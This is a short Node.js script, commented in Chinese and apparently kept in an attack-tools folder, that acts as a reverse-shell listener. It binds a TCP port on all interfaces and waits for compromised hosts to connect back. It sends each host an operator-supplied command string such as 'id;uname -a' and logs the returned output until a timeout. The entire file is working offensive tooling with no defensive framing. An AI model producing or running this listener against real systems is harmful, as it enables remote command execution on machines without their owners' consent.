#!/usr/bin/env node
// revshell_listen.mjs — 反弹 shell 监听器（接收连接、记录输出、可选发送命令）
// 用法: node tools/attacks/revshell_listen.mjs --port 4444 [--send "id;uname -a"] [--timeout 60]
import net from "node:net";
const args = process.argv.slice(2);
let port = 4444, send = "", timeout = 60;
for (let i = 0; i < args.length; i += 1) {
  const t = args[i];
  if (t === "--port") port = Number(args[++i]) || port;
  else if (t === "--send") send = args[++i] || "";
  else if (t === "--timeout") timeout = Math.max(1, Number(args[++i]) || timeout);
}
const server = net.createServer((sock) => {
  const peer = (sock.remoteAddress || "") + ":" + (sock.remotePort || 0);
  console.log(`CONNECTION from ${peer}`);
  if (send) { sock.write(send + "\n"); console.log("SENT: " + send); }
  sock.on("data", (d) => process.stdout.write(`[${peer}] ` + d.toString("utf8")));
  sock.on("close", () => console.log(`CLOSED ${peer}`));
});
server.on("error", (e) => { console.error("LISTEN-ERROR " + String(e.message || e)); process.exit(1); });
server.listen(port, "0.0.0.0", () => console.log(`LISTENING 0.0.0.0:${port} timeout=${timeout}s`));
setTimeout(() => { try { server.close(); } catch {} console.log("LISTEN-TIMEOUT"); process.exit(0); }, timeout * 1000);
